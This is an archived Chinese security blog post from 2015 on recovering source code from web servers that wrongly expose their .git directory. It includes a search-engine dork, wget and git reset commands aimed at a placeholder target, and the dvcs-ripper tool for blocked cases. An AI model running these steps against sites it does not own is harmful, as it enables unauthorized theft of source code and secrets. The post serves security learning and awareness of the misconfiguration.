---
title: 通过.git获取源码
author: virusdefender
blog_name: virusdefender's blog
blog_url: https://strcpy.me/
source_url: https://strcpy.me/index.php/archives/156
published_at: '2015-02-06'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 2015-02-06 本来是看到这个文章，觉得还不错，想简单翻译一下搬到博客上来。结果晚上就发现一篇更详细的ppt。 原 ppt 链接 <http://www.slideshare.net/kost/ripping-web-accessible-git-files>
  中文翻译基于 <http://zone.wooyun...
license: 版权归原作者所有
content_hash: sha256:32de3b1d6a7cf8458dfc05637e69a19a6b1fefa7af6680586f6e90153b466940
---

> **原文标题**：通过.git获取源码
> **作者 / 博客**：virusdefender（[virusdefender's blog](https://strcpy.me/)）
> **原文链接**：<https://strcpy.me/index.php/archives/156>
> **发布日期**：2015-02-06 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

*2015-02-06*

本来是看到[这个文章](https://blog.netspi.com/dumping-git-data-from-misconfigured-web-servers/)，觉得还不错，想简单翻译一下搬到博客上来。结果晚上就发现一篇更详细的ppt。

原 ppt 链接 <http://www.slideshare.net/kost/ripping-web-accessible-git-files>

中文翻译基于 <http://zone.wooyun.org/content/18004>，有修改~

在运行git init初始化代码库的时候
会在当前目录下产生.git目录，用来记录代码的变更等等

.git目录结构如下

```
sky@linux:~/git-repo/test$ tree .git
.git
├── branches
├── config
├── description
├── HEAD
├── hooks
│   ├── applypatch-msg.sample
│   ├── commit-msg.sample
│   ├── post-update.sample
│   ├── pre-applypatch.sample
│   ├── pre-commit.sample
│   ├── prepare-commit-msg.sample
│   ├── pre-push.sample
│   ├── pre-rebase.sample
│   └── update.sample
├── info
│   └── exclude
├── objects
│   ├── info
│   └── pack
└── refs
    ├── heads
    └── tags

9 directories, 13 files
```

发布代码的之后，直接把开发目录拷贝过去（.git）也在里面，然后就中奖了。。。

google一下：`".git" intitle:"index of"`

人肉获取法：

```
mkdir git-test
cd git-test
#下载.git文件
wget --mirror --include-directories=/.git http://www.target.com/.git
cd www.target.com
#版本回退，得到了源代码
git reset --hard
```

如果apache是Options FollowSymLinks，.git访问是403，上面这种人肉法就失效了。。。

需要借助工具，来遍历关键文件并下载恢复：
<https://github.com/kost/dvcs-ripper>

```
rip-git.pl

Example: ./rip-git.pl -v -u http://www.example.com/.git/
```

实例：
[WooYun: 友盟网git服务使用不当导致源代码泄露](http://www.wooyun.org/bugs/wooyun-2014-076372)
[被忽视的开发安全问题](http://drops.wooyun.org/papers/4439)
[HCTF writeup(web)](http://drops.wooyun.org/tips/4070)
[One git command may cause you hacked(CVE-2014-9390)](http://drops.wooyun.org/papers/4386)

git教程（写的真心详细）
<http://www.liaoxuefeng.com/wiki/0013739516305929606dd18361248578c67b8067c8c017b000>

---

[#安全](https://strcpy.me/tags/%E5%AE%89%E5%85%A8/)
|
微信打赏 |
转载必须注明原文链接

![微信打赏二维码](./images/01.webp)

## 欢迎评论

昵称

邮箱

评论内容

提交
